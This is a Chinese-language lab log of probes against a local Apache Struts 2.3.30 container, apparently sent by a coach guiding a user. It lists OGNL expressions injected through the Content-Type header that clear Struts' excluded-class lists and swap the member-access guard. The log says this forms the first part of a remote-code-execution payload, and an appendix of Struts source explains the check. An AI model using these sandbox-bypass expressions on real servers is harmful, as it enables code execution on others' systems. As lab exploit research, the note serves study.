# 陪练从宿主机发的探测（D18）

> 这些请求是陪练从 Windows 宿主机发到 `http://127.0.0.1:8091/` 的，**不是用户亲手发的证据轮**。目的是在给用户下一条命令之前把不确定的前提验掉。
> 请求原文都在 [container-logs.txt](container-logs.txt) 里：每条探测对应一行 `InvalidContentTypeException: … content type header is %{…}`，按出现顺序排列。
> 时间约 09:00–10:15 UTC，没有逐条记时间戳。除 X 之外都只读、不改容器状态。

| # | 目的 | 关键表达式 | 回显 | 日志 |
|---|---|---|---|---|
| A | `OgnlUtil` 能不能取到，两份名单多大 | `#u.getExcludedClasses().size()`、`#u.getExcludedPackageNames().size()` | `n1: 14`、`n2: 3` | 无拦截 |
| B | `commons-io` 的 `IOUtils` 在不在运行时类路径 | `@org.apache.commons.io.IOUtils@DIR_SEPARATOR` | `io: /` | 无拦截 |
| P1 | 表达式里能不能引用 `java.lang.Runtime` 这个类 | `addHeader('rc',@java.lang.Runtime@class)` | `rc: class java.lang.Runtime` | 无拦截 |
| P2 | 经 `ReflectionProvider` 取 `getRuntime` 的方法对象 | `#rp.getMethod(@java.lang.Runtime@class,'getRuntime',true,null)` | 没有 `rp` 头 | 无拦截 |
| P3 | 把 P2 拆开看断在哪一环 | `addHeader('rp',#rp)`，再 `addHeader('m',#m)` | `rp: com.opensymphony.xwork2.ognl.OgnlReflectionProvider@3960e230`；没有 `m` | 无拦截 |
| P4 | 同 P3，参数用空列表代替 `null` | 同上 | 没有 `m` | 无拦截 |
| P5a | 用 `java.beans.Statement` 代为调用，参数 `null` | `new java.beans.Statement(@java.lang.Runtime@class,'getRuntime',null).execute()` | 没有 `rt` 头 | 381 行 `Statement is excluded` |
| P5b | 同上，参数空列表 | 同上 | 没有 `rt` 头 | 414 行 `Statement is excluded` |
| Q1 | OGNL 默认门卫这个静态字段能不能读 | `addHeader('dm',@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` | `dm: ognl.DefaultMemberAccess@79167e30` | 无拦截 |
| Q2 | 上下文里有没有 `_memberAccess` | `addHeader('ma',#_memberAccess)` | 没有 `ma` 头 | 无拦截 |
| Q3 | 两种读法，加一个对照头 | `addHeader('ctl','ctl-ok')`，`addHeader('mb',#_memberAccess)`，`addHeader('mc',#context['_memberAccess'])` | `ctl: ctl-ok`；没有 `mb`、`mc` | 无拦截 |
| W | 经 `OgnlUtil.setProperties` 换门卫 | `#u.setProperties(#{'memberAccess':#dm},#context,#context,false)`，对照头 `c1`，静态调用 `c2` | `c1: setProperties-ok`；没有 `c2` | 543 行 `Integer is excluded`，门卫没换掉 |
| X | 清名单后直接 `setMemberAccess` | 两次 `clear()`，`#context.setMemberAccess(#dm)`，对照头 `c1`，静态调用 `c2` | `c1: setMemberAccess-ok`、`c2: 7` | 无拦截，门卫换掉了 |
| X 之后 | 名单复读 | 同 A | `n1: 0`、`n2: 0` | — |

## 这些探测各自说明了什么

- **A、B**：`OgnlUtil` 可取、名单可读（14 和 3，和 `struts-default.xml` 一致）；`IOUtils` 可达。
- **P1**：`@X@class` 这种类引用不经过门卫，所以 `java.lang.Runtime` 这个 Class 对象拿得到，只是不能对它调方法。
- **P2–P4**：`ReflectionProvider` 取得到（P3 的 `rp` 头），但 `getMethod` 那一步没产生结果，也没有拦截记录，原因没查明，这条路没再走。
- **P5a、P5b**：`java.beans.Statement` 不在名单上，`new` 它照样被拦。这是「拦 `new` 的是 `Class` 目标这条硬规则，和名单无关」的直接证据。
- **Q1**：`ognl.OgnlContext` 在名单上，它的静态字段照样读得到。读静态字段不经过门卫。
- **Q2、Q3**：`#_memberAccess` 读不到，两种读法都为空，对照头正常。流传写法里的「如果」分支在 2.3.30 上不成立。
- **W**：`setProperties` 没抛异常，但门卫没换掉（随后的静态调用仍被拦）。这条路不通。
- **X**：清名单之后 `setMemberAccess` 通过了，随后的静态调用放行。这就是第 6 步 payload 的前三段。X 有副作用：换了当次请求的门卫，推断为请求级，没有单独验证。
- **X 之后的复读**：两份名单仍是 0，是用户第 5 步清空的，全局有效。

## 附录：`SecurityMemberAccess.java` 摘录

来源：Apache 官方仓库，tag `STRUTS_2_3_30`，路径 `xwork-core/src/main/java/com/opensymphony/xwork2/ognl/SecurityMemberAccess.java`，2026-12-28 抓取：
`https://raw.githubusercontent.com/apache/struts/STRUTS_2_3_30/xwork-core/src/main/java/com/opensymphony/xwork2/ognl/SecurityMemberAccess.java`

抓取时泛型尖括号里的内容丢了，下面是省略泛型的原文，只摘和今天有关的四个方法：

```java
public boolean isAccessible(Map context, Object target, Member member, String propertyName) {
    if (checkEnumAccess(target, member)) {
        return true;
    }

    Class targetClass = target.getClass();
    Class memberClass = member.getDeclaringClass();

    if (Modifier.isStatic(member.getModifiers()) && allowStaticMethodAccess) {
        if (!isClassExcluded(member.getDeclaringClass())) {
            targetClass = member.getDeclaringClass();
        }
    }

    if (isPackageExcluded(targetClass.getPackage(), memberClass.getPackage())) {
        LOG.warn("Package of target [#0] or package of member [#1] are excluded!", target, member);
        return false;
    }

    if (isClassExcluded(targetClass)) {
        LOG.warn("Target class [#0] is excluded!", target);
        return false;
    }

    if (isClassExcluded(memberClass)) {
        LOG.warn("Declaring class of member type [#0] is excluded!", member);
        return false;
    }

    boolean allow = true;
    if (!checkStaticMethodAccess(member)) {
        allow = false;
    }
    if (!allow)
        return false;

    return super.isAccessible(context, target, member, propertyName)
            && isAcceptableProperty(propertyName);
}

protected boolean checkStaticMethodAccess(Member member) {
    int modifiers = member.getModifiers();
    if (Modifier.isStatic(modifiers)) {
        return allowStaticMethodAccess;
    } else {
        return true;
    }
}

protected boolean isPackageExcluded(Package targetPackage, Package memberPackage) {
    final String targetPackageName = targetPackage == null ? "" : targetPackage.getName();
    final String memberPackageName = memberPackage == null ? "" : memberPackage.getName();

    for (String packageName: excludedPackageNames) {
        if (targetPackageName.startsWith(packageName) || targetPackageName.equals(packageName)
                || memberPackageName.startsWith(packageName) || memberPackageName.equals(packageName)) {
            return true;
        }
    }
    return false;
}

protected boolean isClassExcluded(Class clazz) {
    if (clazz == Object.class || (clazz == Class.class && !allowStaticMethodAccess)) {
        return true;
    }
    for (Class excludedClass : excludedClasses) {
        if (clazz.isAssignableFrom(excludedClass)) {
            return true;
        }
    }
    return false;
}
```

日志里 `Target class [#0] is excluded!` 打印的是 `target`（例：`class java.lang.Runtime`），判定用的却是 `target.getClass()`。对静态方法调用和 `new`，`target` 是 Class 对象，`target.getClass()` 是 `java.lang.Class`，命中 `isClassExcluded` 的第二个条件。这就是文案有误导性的原因。

`OgnlValueStack.java`（同一个 tag）的 `setOgnlUtil` 把 `OgnlUtil` 的两个集合交给门卫：`securityMemberAccess.setExcludedClasses(ognlUtil.getExcludedClasses())`、`setExcludedPackageNames(ognlUtil.getExcludedPackageNames())`。这和实测「清空 `OgnlUtil` 的名单后 `setMemberAccess` 能过包检查」一致；两个集合是不是同一个引用，没有读 `OgnlUtil.getExcludedClasses()` 的实现确认。
